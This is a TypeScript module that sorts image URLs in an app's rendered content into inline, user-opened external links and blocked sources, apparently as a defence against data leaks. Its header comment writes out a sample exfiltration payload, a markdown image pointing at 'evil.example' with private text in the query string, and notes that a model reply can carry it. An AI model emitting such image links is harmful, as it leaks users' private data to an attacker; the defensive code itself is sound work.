/**
 * Which images the app may load by itself. An `<img src>` is a request the attacker can read: a model reply or a
 * page that says `![](https://evil.example/p.gif?d=<private text>)` leaks that text the moment it renders.
 * So only the app's own origin loads automatically; other hosts become a labelled link the user can choose to open.
 * `public/_headers` enforces the same rule for everything this file does not cover (CSP `img-src`).
 */

/** Third-party hosts that load without a tap. Must match the hosts in the CSP `img-src` of `public/_headers`. */
export const AUTO_LOAD_IMAGE_HOSTS: readonly string[] = ['i.ytimg.com'];

export type ImageSource =
  | { kind: 'inline'; src: string }
  | { kind: 'external'; host: string; href: string }
  | { kind: 'blocked' };

const PLACEHOLDER_ORIGIN = 'https://app.invalid';

/**
 * @param src   the image URL as written in the document
 * @param origin the app origin (`location.origin`); omit when rendering outside a browser
 */
export function classifyImageSource(src: string | undefined | null, origin: string = PLACEHOLDER_ORIGIN): ImageSource {
  const raw = (src ?? '').trim();
  if (!raw) return { kind: 'blocked' };
  let url: URL;
  try {
    url = new URL(raw, origin);
  } catch {
    return { kind: 'blocked' };
  }
  if (url.protocol === 'http:' || url.protocol === 'https:') {
    if (url.origin === origin) return { kind: 'inline', src: raw };
    if (AUTO_LOAD_IMAGE_HOSTS.includes(url.hostname) && url.protocol === 'https:') return { kind: 'inline', src: url.href };
    return { kind: 'external', host: url.hostname, href: url.href };
  }
  // Objects this page created itself (previews of a file being uploaded) carry the page's own origin.
  if (url.protocol === 'blob:' && url.origin === origin) return { kind: 'inline', src: raw };
  if (url.protocol === 'data:' && /^data:image\/(?:png|jpe?g|gif|webp|avif)[;,]/i.test(raw)) return { kind: 'inline', src: raw };
  return { kind: 'blocked' };
}
